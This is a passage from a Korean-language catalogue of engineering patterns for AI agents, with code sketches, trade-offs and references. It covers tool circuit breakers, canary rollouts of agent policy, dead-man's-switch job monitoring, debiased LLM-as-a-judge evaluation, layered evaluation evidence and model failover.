    Open --> HalfOpen: cooldown_elapsed
    HalfOpen --> Closed: probe_succeeds
    HalfOpen --> Open: probe_fails
```

```python
class AgentCircuitBreaker:
    def __init__(self, failure_threshold=3, cooldown_seconds=60):
        self.state = "closed"
        self.failure_count = 0
        self.threshold = failure_threshold
        self.cooldown = cooldown_seconds
        self.opened_at = None

    def call(self, tool_fn, *args, **kwargs):
        if self.state == "open":
            if time.time() - self.opened_at >= self.cooldown:
                self.state = "half_open"  # Allow one probe
            else:
                raise CircuitOpenError(f"Circuit open — tool disabled for {self.cooldown}s")

        try:
            result = tool_fn(*args, **kwargs)
            if self.state == "half_open":
                self.state = "closed"
                self.failure_count = 0
            return result
        except Exception as e:
            self.failure_count += 1
            if self.failure_count >= self.threshold:
                self.state = "open"
                self.opened_at = time.time()
            raise
```

```python
# In your agent's tool execution layer
breakers = {
    "web_search": AgentCircuitBreaker(failure_threshold=3, cooldown_seconds=60),
    "code_exec": AgentCircuitBreaker(failure_threshold=2, cooldown_seconds=120),
    "database":  AgentCircuitBreaker(failure_threshold=3, cooldown_seconds=30),
}

def execute_tool(tool_name, *args):
    breaker = breakers.get(tool_name)
    if breaker:
        return breaker.call(tools[tool_name], *args)
    return tools[tool_name](*args)
```

### Problem

외부 tool(API, 데이터베이스, 웹 스크레이퍼, 코드 실행기)을 쓰는 agent는 endpoint가 저하되거나 사용 불가가 되어도 계속 호출하며, 성공하지 않을 재시도에 토큰을 소모함. 그 결과 토큰 낭비, 지연 증폭, 연쇄 실패(하나의 tool이 죽으면 agent 전체가 멈춤)가 생김. model 수준 failover와 달리, tool 수준 실패에서는 agent가 세션 중에 특정 tool이 고장 났음을 알고 사용을 멈춰야 함.

### Solution

분산 시스템의 고전적인 Circuit Breaker 패턴을 agent tool 호출에 적용함. breaker가 각 tool 호출을 감싸고 실패율을 추적하며 세 상태를 오감: Closed(정상 통과, 실패 횟수 집계), Open(실제 호출 없이 즉시 차단하고 캐시된 오류나 fallback 반환), Half-Open(probe 호출 1회 허용, 성공 시 Closed, 실패 시 Open). agent 특화 요소로 N회 실패뿐 아니라 N 토큰 낭비 기준의 token-aware threshold를 둠. circuit이 열리면 system prompt에 알려 대체 tool을 고르게 하고(fallback routing), tool마다 별도 breaker를 둠. 상태는 세션 단위로 agent 세션 사이에 초기화함.

### When to use

- agent가 실패할 수 있는 외부 API나 tool을 호출함
- 재시도가 진전 없이 토큰을 소모함
- fallback용 tool provider가 여러 개 있음

### Avoid when

- 모든 tool이 로컬이고 결정적임
- 재시도 로직이 없는 single-shot agent

### Trade-offs: Pros

- 고장 난 tool에 대한 헛된 재시도로 인한 토큰 낭비를 막음
- graceful degradation 가능: 사용 가능한 tool로 계속 작업함
- 자가 복구: half-open probe가 회복된 tool을 자동으로 복원함
- 구현이 간단함(핵심 로직 약 50줄)
- 세션 단위 상태라 영속 breaker의 상태 관리 복잡성을 피함

### Trade-offs: Cons

- tool 호출 주변에 간접 계층이 추가됨
- threshold 조정에 각 tool의 실패 특성 이해가 필요함
- 재시도 1회로 자연 해결될 간헐적 오류를 가릴 수 있음
- agent가 CircuitOpenError를 적절히 처리하도록 prompt해야 함(fallback 인지)
- 신뢰도 높은 tool이 1~2개뿐인 agent에는 쓸모가 적음

### How to use it

**적용할 때:**

- 에이전트가 각각 따로 실패할 수 있는 외부 도구를 3개 이상 써요
- 도구의 신뢰성이 일정하지 않아요 (rate limit이 있는 API, 웹 스크레이퍼, 서드파티 서비스)
- 에이전트 세션이 길어서 세션 중간에 도구가 복구될 수 있어요

**구현 단계:**

1. **각 도구를 감싸요.** 도구마다 따로 circuit breaker 인스턴스를 써요
2. **도구 특성에 맞게 임계값을 정해요:**
  - 빠른 API (search, weather): threshold=3, cooldown=30s
  - 느린 도구 (web scraping, compilation): threshold=2, cooldown=120s
3. **circuit이 열렸을 때의 fallback 동작을 정해요:**
  - 캐시되었거나 오래된 결과가 있으면, 그 결과를 돌려줘요
  - 다른 도구로 보내요 (예: search provider를 바꿔요)
  - 도구를 쓸 수 없다고 에이전트에게 알려서, 에이전트가 계획을 바꿀 수 있게 해요
4. **circuit 상태 변화를 로그로 남겨요.** 관측성을 위해서예요

**에이전트 루프와 통합:**

(코드는 위 Diagrams & Code에 있어요)

### Evidence

- **근거 등급:** `medium`
- **가장 가치 있는 발견:**
  - 서킷 브레이커는 마이크로서비스 아키텍처(Netflix Hystrix, Resilience4j, Polly)에서 프로덕션으로 검증되었고, 이 패턴은 에이전트 도구 호출에 그대로 적용돼요
  - 2025-26년 에이전트 관련 실무 자료(Maxim의 프로덕션 가이드, ToolRoute의 신뢰성 패턴 글)는 LLM 애플리케이션과 에이전트 도구 실패에 서킷 브레이커를 권장해요
- **검증되지 않음 / 불분명:** 에이전트 작업에 맞는 최적 임계값과 쿨다운 값은 도구 유형과 지연 특성에 따라 크게 달라요. 에이전트 시스템에서 서킷 브레이커로 절약한 토큰을 측정한 공개 자료는 찾지 못했어요. 토큰 낭비를 줄이는 이점은 현재 정성적인 수준이에요

### References

- [Martin Fowler: CircuitBreaker](https://martinfowler.com/bliki/CircuitBreaker.html) — 이 패턴의 표준 설명이에요
- [Release It! (Michael Nygard, 2007)](https://pragprog.com/titles/mnee2/release-it-second-edition/) — 원래의 운영 환경 패턴이에요
- [Netflix Hystrix](https://github.com/Netflix/Hystrix) — 대규모 운영 환경의 구현이에요
- [Resilience4j](https://resilience4j.readme.io/) — 가벼운 Java 구현이에요
- [Retries, Fallbacks, and Circuit Breakers in LLM Apps: A Production Guide (Maxim)](https://www.getmaxim.ai/articles/retries-fallbacks-and-circuit-breakers-in-llm-apps-a-production-guide) — 에이전트 시대의 실무자 관점 설명이에요
- [How AI Agents Handle Tool Failures: Reliability Patterns for Production (ToolRoute)](https://www.toolroute.ai/blog/how-ai-agents-handle-tool-failures) — 에이전트 도구 호출에 쓰는 circuit breaker예요 (2026)
- 관련: [Failover-Aware Model Fallback](https://failover-aware-model-fallback.md/) — 모델 제공자의 장애를 처리해요 (상호 보완)
- 관련: [Action Caching & Replay](https://action-caching-replay.md/) — circuit이 열린 상태에서 캐시된 결과를 fallback으로 쓸 수 있어요

---

## Canary Rollout and Automatic Rollback for Agent Policy Changes

`canary-rollout-and-automatic-rollback-for-agent-policy-changes` · [View Original →](https://agentic-patterns.com/patterns/canary-rollout-and-automatic-rollback-for-agent-policy-changes/)

> agent policy 변경을 먼저 작은 트래픽 일부에 배포하고, guardrail 지표를 모니터링하며, 마지막 안정 버전으로 자동 rollback함.

### Diagrams & Code

```javascript
policy = registry.current_candidate()
traffic = splitter.assign(request, canary_percent=5)

response = run_agent(policy if traffic.canary else registry.stable())
metrics.ingest(response, policy.version)

if monitors.breach(policy.version):
    registry.rollback_to_stable()
    alert("auto rollback executed", policy.version)
```

### Problem

agent 동작은 prompt 업데이트, tool policy, routing 규칙, evaluator threshold를 통해 자주 바뀜. 작은 policy 수정도 비용, 지연, 안전, 작업 품질에 넓은 회귀를 만들 수 있음. 단계적 노출 없는 전체 배포는 rollback을 느리게 하고 사용자 영향을 키움.

### Solution

agent policy 변경을 production 릴리스처럼 다룸: 작은 트래픽 일부에 먼저 배포하고, 선행 지표를 모니터링하며, guardrail 위반 시 자동 rollback함. 핵심 구성 요소는 고정 비율을 새 policy로 보내는 traffic splitter, 불변 식별자를 가진 policy version registry, 품질·지연·실패율·안전 flag·지출·목표 달성률·무한 루프 감지를 위한 실시간 monitor, 수동 개입 없이 이전 안정 policy를 복원하는 rollback 자동화임. 선택적으로 shadow mode로 사용자 노출 전에 기술적 안정성을 검증함. 예시 단계(출처가 규정한 값은 아니므로 트래픽과 위험에 맞게 조정): 1% canary, 5-10% 검증 단계(더 엄격한 threshold), 25-50% soak 기간, 모든 SLO와 안전 조건이 유지될 때만 100% 배포. rollback trigger는 배포 전에 정의하고, 오탐을 피하기 위해 관찰 window(예: 2분 이상)를 두며, 항상 마지막 known-good 버전으로 결정적으로 복원함.

### When to use

- prompt, tool policy, routing 규칙이 자주 바뀜
- 작은 policy 수정이 비용, 지연, 안전, 품질의 회귀를 일으킬 수 있음

### Avoid when

- 회귀를 감지할 실시간 telemetry가 없음
- policy가 버전 관리되지 않아 rollback으로 known-good 상태를 복원할 수 없음

### Trade-offs: Pros

- 영향 범위(blast radius)를 제한함
- 복구 시간을 줄임

### Trade-offs: Cons

- 릴리스 orchestration이 필요함
- 더 풍부한 telemetry가 필요함
- 명확한 버전 관리 습관이 필요함

### How to use it

- 외부 동작을 바꿀 수 있는 모든 변경에 이 패턴을 써요: 프롬프트, 도구, evaluator 로직, 메모리 정책, 라우팅.
- 롤아웃을 시작하기 전에 롤백 트리거를 정해요. 오탐을 피하려면 관찰 기간(예: 2분 이상)을 설정해요.
- 롤백은 결정적으로 유지해요: 항상 마지막으로 정상 동작한 버전을 복원해요.
- 사고를 재현할 수 있도록 정책 아티팩트를 버전 메타데이터와 함께 저장해요.

### References

- [https://martinfowler.com/bliki/CanaryRelease.html](https://martinfowler.com/bliki/CanaryRelease.html)
- [https://sre.google/sre-book/monitoring-distributed-systems/](https://sre.google/sre-book/monitoring-distributed-systems/)
- [https://arxiv.org/html/2508.03858v3](https://arxiv.org/html/2508.03858v3) - MI9 Runtime Governance Framework (2025)
- [https://arxiv.org/html/2512.03180v1](https://arxiv.org/html/2512.03180v1) - AGENTSAFE 안전성 평가 (2025)
- [https://langfuse.com/docs](https://langfuse.com/docs) - Langfuse 프롬프트 관리: 평가 게이트가 있는 버전 관리 프롬프트예요. 단계별 프롬프트 롤아웃을 LLM-ops로 구현한 사례예요 (오픈 소스: [https://github.com/langfuse/langfuse](https://github.com/langfuse/langfuse))

---

## Dead-Man's Switch for Scheduled Agent Jobs

`dead-mans-switch-for-scheduled-agent-jobs` · [View Original →](https://agentic-patterns.com/patterns/dead-mans-switch-for-scheduled-agent-jobs/)

> 각 scheduled job이 로그에 성공 sentinel을 쓰고, 별도 checker가 sentinel이 없거나 오래되면 task를 등록함.

### Diagrams & Code

```javascript
for task in tracked_tasks:
    log = latest_log(task)
    if task.manual and log is None:        status = MANUAL_OK
    elif log is None or age(log) > task.window: status = STALE
    elif task.sentinel not in log.text:    status = NO_SENTINEL
    else:                                  status = FRESH
    if status not in (FRESH, MANUAL_OK):
        file_finding(task, status)   # lands in the agent's task queue
```

### Problem

agent workspace에는 아침 digest, 백그라운드 task manager, 주간 self-audit, 메모리 통합 같은 scheduled job이 쌓임. 이 job들은 조용히 실패함. scheduler 설정 오류, 만료된 OAuth 토큰, 권한 회귀는 사람이 보는 곳에 오류를 내지 않고 로그가 그냥 사라짐. 부재를 감시하는 것이 없어 고장 난 일일 job이 몇 주 동안 방치될 수 있음.

### Solution

모니터링 방향을 뒤집어, 오류가 아니라 성공의 부재에 알림을 냄. 모든 scheduled job은 마지막 동작으로 실행별 로그에 명시적 성공 sentinel(예: MORNING_BRIEF_OK)을 씀. freshness checker는 각 task의 주기와 staleness window를 알고 task별 최신 로그를 검사함: sentinel이 있고 최근이면 FRESH, 없거나 오래되면 finding을 등록함. finding은 별도 dashboard가 아니라 운영자가 이미 읽는 agent 자체 task queue에 들어감. task별 manual flag로 on-demand job을 staleness 검사에서 제외해 오경보를 막음. checker는 감시 대상과 다른 주기(주간 audit와 on-demand)로 실행되어, 새 인프라 없이 감시자를 누가 감시하느냐 문제를 해결함.

### When to use

- 2개 이상의 scheduled agent job이 무인으로 실행됨
- 만료된 토큰, scheduler 오류, 권한 변경으로 job이 조용히 실패할 수 있음
- 실행별 영속 로그가 있음

### Avoid when

- job이 실행은 되지만 잘못된 출력을 냄(sentinel로 감지 불가)
- 정기 주기가 없는 on-demand job만 있음

### Trade-offs: Pros

- 설정 검사로는 못 잡는 실패 유형을 잡음('설정됨'은 '실행 중'이 아님)
- 외부 서비스가 필요 없음
- sentinel 규칙은 job당 한 줄의 비용만 듦

### Trade-offs: Cons

- job이 추가·삭제될 때마다 task별 설정을 최신으로 유지해야 함
- 실행은 되지만 쓰레기 출력을 내는 job도 sentinel을 통과함
- checker 자체에도 실행할 host 주기가 필요함

### How to use it

워크스페이스에 예약된 agent job이 2개 이상 있으면 도입할 가치가 있어요. 필요 조건은 이래요: 실행마다 남는 영구 로그, 모든 job의 지침에 적어 둔 success-sentinel 규칙, 그리고 이미 믿을 수 있는 주기로 호출하는 checker가 필요해요(반복 self-audit이 자연스러운 호스트예요). staleness 기간은 작업마다 조정해요. 2시간마다 도는 job과 매주 도는 job은 "늦음"의 정의가 달라야 해요.

### Evidence

- **근거 등급:** `medium`
- **가장 가치 있는 발견:** 운영 환경에서 며칠 동안 조용히 이어진 실패를 잡았어요(권한 회귀 때문에 매일 도는 작업이 읽기 전용으로 실행됐어요. 설정은 맞아 보였지만, 빠진 sentinel이 실제로는 아니라는 것을 보여 줬어요). 이 바탕의 역전 방식은 사람이 관리하는 cron 작업에서 오래전부터 자리 잡았어요([Healthchecks.io](http://healthchecks.io/)).
- **검증되지 않음 / 불명확:** 에이전트용 변형은 운영 workspace 하나에서만 검증했어요. 실행은 되지만 잘못된 출력을 내는 작업에 대해서는 아무것도 알려 주지 않아요(그런 종류에는 synthetic canary와 함께 써요).

### References

- [agent-workspace-architecture — PATTERNS.md](https://github.com/jimy-r/agent-workspace-architecture/blob/main/PATTERNS.md): 이 패턴을 뽑아낸 실제 운영 구현이에요 (freshness-checker 상세 내용은 META_[ARCHITECTURE.md](http://architecture.md/)에 있어요)
- [Healthchecks.io](https://healthchecks.io/): 사람이 돌리는 작업에 대해 "성공 신호가 없으면 알림" 방식을 처음 정착시킨 cron 모니터링 서비스예요

---

## Debiased LLM-as-a-Judge Evaluation

`debiased-llm-as-a-judge-evaluation` · [View Original →](https://agentic-patterns.com/patterns/debiased-llm-as-a-judge-evaluation/)

> 모델 judge의 점수가 release를 결정하기 전에 체계적 왜곡을 제거하는 패턴. 각 pairwise 비교의 순서를 바꾸고, 근거를 인용하는 좁은 pass/fail rubric 항목으로 채점하고, reference answer와 다른 model family의 judge를 제공하고, 먼저 사람 label과의 일치도를 측정함.

### Diagrams & Code

```mermaid
flowchart TB
    candA["Candidate A"] --> j1["Judge call with A first"]
    candB["Candidate B"] --> j1
    candA --> j2["Judge call with B first"]
    candB --> j2
    rub["Rubric items: one pass or fail question each, with an evidence quote"] --> j1
    rub --> j2
    ref["Reference answer for factual and reasoning items"] --> j1
    ref --> j2
    j1 --> sw{"Same winner in both orders?"}
    j2 --> sw
    sw -->|"yes"| win["Counted verdict"]
    sw -->|"no"| tie["Tie, or escalate to a stronger judge or a person"]
    code["Code grader: schema, arithmetic, exact strings, tool arguments"] --> rep["Report per rubric item"]
    win --> rep
    tie --> rep
    cal["Human-labeled slice: agreement per item, bias probes"] -.->|"below target: repair the judge before it gates"| rub
    rep -.->|"compared with"| cal
```

```javascript
def score(candidate):                            # one output: one pass/fail verdict per rubric item
    verdict = {}
    for item in RUBRIC:
        if item.kind == "code":                  # schema, arithmetic, tool arguments
            verdict[item] = item.check(candidate)   # deterministic: no judge call
        else:
            verdict[item] = judge(item.ask, candidate, reference=item.reference)
            require verdict[item].quote in candidate.text  # no evidence quote, no verdict
    return verdict

def compare(a, b, reference=None):               # pairwise: the judge sees both orders
    ab, ba = judge_pair(a, b, reference), judge_pair(b, a, reference)  # A, B, or TIE
    if ab == ba and ab != TIE: return ab         # the same winner in both orders: count it
    return TIE                                   # else a tie, or escalate to a person

def calibrate(judge_version, labeled):           # people gave a verdict for each item
    for item in judge_items(RUBRIC):
        tp, fp, fn = confusion(judge_version, labeled, item)
        require precision(tp, fp) >= item.min_precision
        require recall(tp, fn) >= item.min_recall
    for probe in bias_probes(labeled):           # swapped order, padded copy, same-family pair
        require judge_version(probe.input) == probe.expected
```

### Problem

모델 judge(LLM-as-a-judge)는 정답이 없는 출력의 일반적 채점기이지만, 전체 점수나 둘 중 더 나은 쪽을 묻는 일반 prompt는 체계적 오류를 만들고 release gate가 그 오류를 그대로 물려받음. Zheng et al.은 MT-bench에서 position bias(GPT-4는 순서를 바꿔도 같은 판정이 65.0%, GPT-3.5 46.2%, Claude-v1 23.8%), verbosity bias(정보 없이 늘린 답을 GPT-3.5와 Claude-v1이 91.3%, GPT-4가 8.7% 선호), self-enhancement bias(GPT-4가 자신의 승률을 사람보다 10% 높게 줌)를 측정함. 또한 judge는 사실과 산술에서 틀릴 수 있으며, GPT-4는 수학 판정 20건 중 14건에서 틀린 답을 맞다고 판정함. 그 결과 순서 의존, 길이 보상, 다른 family의 regression 은폐, 어떤 요구 사항이 실패했는지 모르는 문제가 생김.

### Solution

의미 판단이 필요한 항목에만 모델 judge를 유지하고, 네 가지 통제로 왜곡을 제거한 뒤 gate 전에 calibrate함. 1) 순서 교환: 각 쌍을 (A, B)와 (B, A)로 채점하고 두 순서에서 같은 후보가 이길 때만 승리로 세며, 판정이 다르면 tie 처리하거나 더 강한 judge나 사람에게 넘김. 2) pass/fail rubric 항목 분해: '1–10점' 대신 관찰 가능한 요구 사항 하나를 묻는 좁은 항목을 쓰고, 판정 전에 근거 인용을 요구하며 인용 없는 판정은 거부함. schema, 산술, 정확한 문자열, tool-call 인자는 코드로 채점함. 3) 사실·추론 항목에 golden answer 같은 reference를 prompt에 넣고, 다른 model family의 judge 하나 또는 두 family의 judge 둘을 써서 일치할 때만 pass로 셈. 4) 사람이 사례 일부를 항목별로 label하고, 항목별 일치도(precision/recall 또는 Cohen's kappa), position bias, verbosity bias, family 선호를 측정하며, judge 모델·prompt·rubric이 바뀌면 다시 calibrate함.

### When to use

- 모델이 두 출력을 비교하거나 한 출력을 기준에 맞춰 채점할 때
- judge 점수가 release를 결정하거나, regression을 표시하거나, reward model을 학습시킬 때
- 후보들의 길이나 완성도가 다르거나, 후보가 judge와 같은 family에서 나올 때
- 테스트 대상 시스템은 그대로인데 judge 모델이나 prompt를 바꾼 뒤 점수가 바뀌었을 때

### Avoid when

- 요구 사항이 결정적일 때(schema, 산술, 정확한 문자열): 코드로 채점
- rubric도 label된 예시도 없는 취향 판단일 때
- judge를 테스트하기 위해 사례 일부를 label할 사람이 없을 때

### Trade-offs: Pros

- 판정이 후보의 순서, 길이, family에 의존하지 않음
- 각 판정이 근거를 담아, 실패한 항목이 무엇을 고칠지 보여 줌
- calibration 수치가 judge가 어떤 종류의 사례에서 신뢰할 만한지 보여 줌
- 코드가 각 invariant를 더 빠르게, 오류 없이 채점함

### Trade-offs: Cons

- 비교마다 judge 호출 2번, 판정마다 근거 token이 필요함
- label된 일부 사례에 사람 시간이 들고, judge가 바뀔 때마다 새로 해야 함
- 일관된 승리만 세므로 tie 비율이 늘어남
- 좁은 항목은 rubric에 없는 품질을 놓칠 수 있음

### How to use it

1. **코드로 채점할 수 있는 것은 코드로 채점해요.** 스키마 유효성, 산술, 정확한 문자열, 도구 호출 인자는 코드 채점기로 보내요. Anthropic은 이 방법을 1순위로 둬요: "Fastest and most reliable". 의미 판단이 필요한 항목만 judge에게 보내요.
2. **항목마다 질문 하나를 써요.** 각 항목을 관찰할 수 있는 요구 사항 하나와 통과 조건 하나에 연결해요. 더 긴 답이 점수를 올릴 수 있으면, 길이 한도를 항목으로 추가해요.
3. **판정 전에 근거를 요청해요.** judge는 후보 답을 인용해요. 인용이 없는 판정은 거부해요. 인용이 후보 답에 없는 판정도 거부해요([Evidence Questions, Not Verdict Questions](https://evidence-questions-not-verdict-questions.md/) 참고).
4. **비교할 때마다 순서를 바꿔요.** 두 순서에서 모두 일치하는 승리만 세요. 무승부 비율을 추적해요. 비율이 높으면, 이 judge에게 쌍들이 너무 비슷하다는 뜻이에요.
5. **프롬프트에 기준 답을 넣어요.** 사실을 다루는 각 테스트 케이스에 golden answer나 정답 사실을 저장해요. 테스트 케이스에 golden answer가 없으면, judge가 먼저 자기 답을 쓰게 해요.
6. **judge의 모델 계열을 바꿔요.** 모델이 자기 출력을 유일한 judge로 채점하게 하지 마요. 다른 계열의 judge를 쓰거나, 두 계열의 judge 두 개를 써요. judge들이 일치할 때만 통과로 세요.
7. **judge를 고정하고 기록해요.** judge 모델, 그 버전, 그 프롬프트를 고정해요. 각 결과와 함께 이것들을 저장해요. 그러면 팀은 judge의 변경과 시스템의 변경을 구분할 수 있어요.
8. **보정한 다음 게이트로 써요.** 사람이 일부 데이터에 라벨을 붙여요. 항목마다 일치도를 계산해요. bias probe를 세트에 추가해요. judge 모델, 프롬프트, rubric이 바뀔 때마다 다시 보정해요.
9. **대화 전체를 보여 줘요.** 멀티턴 평가에서는 모든 턴을 프롬프트 하나에 넣어 judge에게 줘요. Zheng et al.은 프롬프트를 나누면 judge가 assistant의 앞선 답을 찾지 못할 수 있다는 것을 발견했어요. 한 예에서 GPT-4는 그 결과 부정확한 판정을 내렸어요.
10. **이웃 패턴과 함께 써요.** [Deterministic Grader in the Loop](https://deterministic-grader-in-the-loop.md/)는 self-review 루프에서 judge를 대신해요. [Anti-Reward-Hacking Grader Design](https://anti-reward-hacking-grader-design.md/)는 채점기를 꼼수에 강하게 만들어요. [Workflow Evals with Mocked Tools](https://workflow-evals-with-mocked-tools.md/)는 workflow eval의 agent-as-judge 부분을 CI에서 실행해요. [RLAIF (Reinforcement Learning from AI Feedback)](https://rlaif-reinforcement-learning-from-ai-feedback.md/)는 judge 라벨로 학습해요. 그래서 편향된 judge는 편향된 보상이 돼요.

### Evidence

- **근거 등급:** `high` (전문가 레이블러 58명과 MT-bench의 전문가 투표 약 3,000개, 그리고 Chatbot Arena의 크라우드 투표를 쓴 연구예요. 이 연구는 NeurIPS 2023 Datasets and Benchmarks Track에 실렸어요. 벤더 문서도 루브릭 설계와 채점기 순서에 동의해요.)
- **가장 중요한 발견:**
  - Zheng et al.은 MT-bench의 각 첫 턴 질문마다 비슷한 답변 두 개로 위치 테스트를 만들었어요. "Most LLM judges favor the first position". 저자들은 답변이 너무 비슷해서 사람도 항상 구별하지 못했다고 적었어요.
  - 장황함 편향: 답변 23개에 "repetitive list" 공격을 했을 때, GPT-3.5와 Claude-v1은 91.3%의 경우에 더 긴 답변을 골랐어요. GPT-4는 8.7%였어요. 연구의 judge들은 똑같은 답변 두 개에 항상 무승부를 냈어요. 그래서 똑같은 복사본으로 하는 테스트는 이 편향을 찾지 못해요.
  - 채점 능력: 수학 문제 10개(위치를 바꾼 판정 20개)에서 GPT-4는 틀린 답을 맞다고 했어요. 기본 프롬프트에서 14번, chain-of-thought에서 6번, 참조 답변이 있을 때 3번이었어요.
  - 일치도: 무승부를 뺀 MT-bench 투표에서 GPT-4는 사람과 85% 일치했어요. 사람끼리는 81% 일치했어요. 무승부를 넣으면 70%였어요.
  - Anthropic은 채점기 순서를 정해요: "Code-based grading: Fastest and most reliable". 모델 judge에 대해서는: "Test to ensure reliability first, then scale."
- **확인 안 됨 / 불명확:** Zheng et al.은 위치 바꾸기, few-shot 예시, chain-of-thought, 참조 답변을 테스트했어요. 자기 선호 편향을 통제하려고 다른 계열의 judge를 쓰는 테스트는 하지 않았어요. CI에서 judge용 보정 게이트를 테스트한 출처도 없어요. few-shot 예시는 GPT-4의 일관성을 65.0%에서 77.5%로 올렸어요. 하지만 "high consistency may not imply high accuracy"이고, 긴 프롬프트 때문에 호출 비용이 4배 늘었어요. 출처들은 2023년 모델에서 편향을 측정했어요. 현재 모델에서 각 편향의 크기는 알려 주지 않아요.

### References

- [Judging LLM-as-a-Judge with MT-Bench and Chatbot Arena](https://arxiv.org/abs/2306.05685) (Zheng et al., NeurIPS 2023): 위치 편향, 장황함 편향, 자기 선호 편향, 위치 바꾸기, 참조 기반 판정, 사람과의 일치도를 다뤄요.
- [Define success criteria and build evaluations](https://platform.claude.com/docs/en/test-and-evaluate/develop-tests) (Anthropic 문서): grader의 순서, rubric 설계, 규모를 키우기 전의 신뢰도 테스트를 다뤄요.
- 관련 패턴: [Deterministic Grader in the Loop](https://deterministic-grader-in-the-loop.md/) (judge 대신 코드로 만든 채점기), [Anti-Reward-Hacking Grader Design](https://anti-reward-hacking-grader-design.md/) (grader를 속이는 행동을 막아요), [Workflow Evals with Mocked Tools](https://workflow-evals-with-mocked-tools.md/) (agent-as-judge 기준을 CI에서 실행해요), [RLAIF (Reinforcement Learning from AI Feedback)](https://rlaif-reinforcement-learning-from-ai-feedback.md/) (judge 라벨을 학습 신호로 써요)

---

## Evidence-Layered Evaluation for Interactive Agents

`evidence-layered-evaluation-for-interactive-agents` · [View Original →](https://agentic-patterns.com/patterns/evidence-layered-evaluation-for-interactive-agents/)

> interactive agent 실행을 task outcome assertion으로 채점하고, 각 결과를 actions, screenshots, replays, network, messages의 계층형 증거와 연결함

### Diagrams & Code

```text
task + policy -> isolated run -> action/visual/network/message capture
                              |
                              v
                         outcome verifier
                              |
                     score + evidence bundle
```

### Problem

interactive agent는 잘못된 plan, 잘못된 click, 일시적인 site 응답, 관련 상태를 관찰하지 못하는 evaluator 등 여러 이유로 잘못된 결과에 도달할 수 있음. 단일 success/failure 점수는 이런 원인을 숨기고 regression 재현을 어렵게 만듦. 특히 live website나 desktop application에서 task를 실행할 때 더 어려움.

### Solution

task outcome을 주요 판단 신호로 유지하면서 평가 증거를 계층별로 수집함. 실행마다 (1) final-state 또는 request-level assertion, (2) 순서대로 기록한 actions, (3) screenshots 등 시각 상태, (4) timing이 중요할 때 session replay, (5) browser 상태만으로 부족할 때 network requests, (6) 각 action으로 이어진 agent messages를 기록함. verifier는 결과를 보고하고, 그 결과를 설명하는 가장 작은 증거 계층과 연결함. 계층은 timestamp를 붙이고 run ID로 서로 연관시킴. 민감한 task에서는 collector를 끌 수 있으나, evaluator는 누락된 증거를 조용히 성공으로 처리하지 말고 어떤 계층을 사용할 수 있었는지 명시함.

### When to use

- browser 또는 desktop agent가 단일 pass/fail 점수로는 드러나지 않는 원인으로 실패하는 경우
- live site나 app에서 regression 재현이 어려운 경우
- 사람이 모호한 결과를 판정해야 하는 경우

### Avoid when

- 하나의 assertion으로 완전히 검증되는 결정적 출력의 task
- storage 및 instrumentation overhead를 허용할 수 없는 경우
- network 및 message log가 보관할 수 없는 민감 데이터를 담게 되는 경우

### Trade-offs: Pros

- 더 실행 가능한 실패 분석
- 더 쉬운 regression 분류
- 자동 검증과 사람 검토를 모두 지원
- live task 성능 주장을 감사 가능하게 만듦

### Trade-offs: Cons

- 계층마다 storage 및 instrumentation overhead 증가
- network 및 message log에 민감 데이터가 포함될 수 있음
- clock drift와 불완전한 수집이 연관 분석을 복잡하게 만들 수 있음
- 더 풍부한 증거가 evaluator의 정확성을 보장하지 않음

### How to use it

1. 에이전트를 실행하기 전에 작업 수준의 성공 assertion을 정의해요. 예를 들어 상태 변경이나 가로챈 요청을 써요.
2. 격리된 브라우저 또는 데스크톱 환경에서 에이전트를 실행해요. 모든 이벤트에 안정적인 run identifier를 붙여요.
3. 기본으로 액션과 에이전트 메시지를 기록해요. 알려진 관찰 공백에 답할 때 스크린샷, 비디오, 네트워크 캡처를 추가해요.
4. 먼저 assertion을 평가해요. 그다음 evidence bundle로 실패를 분류하고, 애매한 결과를 판정해요.
5. 타임스탬프, harness/model 버전, 작업 버전, 켠 evidence layer를 담은 간결한 manifest를 보관해요. 그러면 다른 평가자가 비교를 재현할 수 있어요.

### Evidence

- **근거 등급:** `medium`
- **가장 가치 있는 발견:** 근거 레이어를 분리하면 계획, 상호작용, 환경 실패를 진단하기 쉬워요. 요청 수준의 assertion은 화면에 보이지 않는 상태 전이를 검증할 수 있어요. 다시 재생할 수 있는 번들이 있으면 사람의 판정과 회귀 분석을 실제로 할 수 있어요.
- **검증되지 않음 / 불명확:** 각 레이어의 상대적 가치는 작업과 사이트에 따라 달라요. 보편적인 레이어 순서나 저장 예산은 아직 정해지지 않았어요.

### References

- [ClawBench](https://github.com/TIGER-AI-Lab/ClawBench) — 라이브 웹 에이전트 평가에서 계층형 증거 수집을 구현한 예시예요 (기여자가 관리해요. 규범 표준이 아니라 구현 사례로 인용해요).
- [BrowserGym](https://github.com/ServiceNow/BrowserGym) — 웹 에이전트 환경과 평가 도구예요.
- [WebArena](https://github.com/web-arena-x/webarena) — 자율 에이전트 평가를 위한 현실적인 웹 환경이에요.

---

## Failover-Aware Model Fallback

`failover-aware-model-fallback` · [View Original →](https://agentic-patterns.com/patterns/failover-aware-model-fallback/)

> 모델 실패를 원인별로 분류하고, 재시도 가능한 오류일 때만 모델 체인을 따라 fallback함. auth, billing 오류와 사용자 중단에는 즉시 실패함.

### Diagrams & Code

```typescript
type FailoverReason =
  | "timeout"
  | "rate_limit"
  | "auth"
  | "billing"
  | "format"
  | "context_overflow";

type ModelCandidate = {
  provider: string;
  model: string;
};

async function runWithModelFallback<T>(params: {
  candidates: ModelCandidate[];
  run: (provider: string, model: string) => Promise<T>;
}): Promise<{ result: T; provider: string; model: string; attempts: Attempt[] }> {
  const attempts: Attempt[] = [];

  for (const candidate of params.candidates) {
    try {
      const result = await params.run(candidate.provider, candidate.model);
      return { result, provider: candidate.provider, model: candidate.model, attempts };
    } catch (err) {
      const reason = classifyFailoverReason(err);
      if (reason === "auth" || reason === "billing") {
        throw err;  // Retry won't help
      }
      if (isUserAbort(err)) {
        throw err;  // User canceled; don't fallback
      }
      attempts.push({ provider: candidate.provider, model: candidate.model, error: err, reason });
      // Continue to next candidate
    }
  }

  throw new Error(`All models failed: ${attempts.map(a => a.error).join(" | ")}`);
}

function classifyFailoverReason(err: unknown): FailoverReason | null {
  const status = getStatusCode(err);
  if (status === 402) return "billing";
  if (status === 429) return "rate_limit";
  if (status === 401 || status === 403) return "auth";
  if (status === 408) return "timeout";

  const message = getErrorMessage(err).toLowerCase();
  if (message.includes("timeout") || message.includes("timed out")) return "timeout";
  if (message.includes("rate limit") || message.includes("too many requests")) return "rate_limit";
